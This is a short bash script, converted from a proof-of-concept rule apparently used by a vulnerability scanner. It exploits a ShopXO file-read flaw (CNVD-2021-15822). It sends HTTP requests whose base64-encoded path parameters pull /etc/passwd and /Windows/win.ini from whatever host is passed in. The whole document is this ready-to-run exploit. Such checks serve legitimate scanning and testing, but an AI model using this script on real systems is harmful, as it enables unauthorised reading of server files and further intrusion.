#!/bin/bash
# Converted from pocs\shopxo-cnvd-2021-15822.yml


echo "Using ./bin/httpie.exe to run rule Linux0..."
./bin/httpie.exe GET "$1/public/index.php?s=/index/qrcode/download/url/L2V0Yy9wYXNzd2Q="

echo "Using ./bin/httpie.exe to run rule Windows0..."
./bin/httpie.exe GET "$1/public/index.php?s=/index/qrcode/download/url/L1dpbmRvd3Mvd2luLmluaQ="
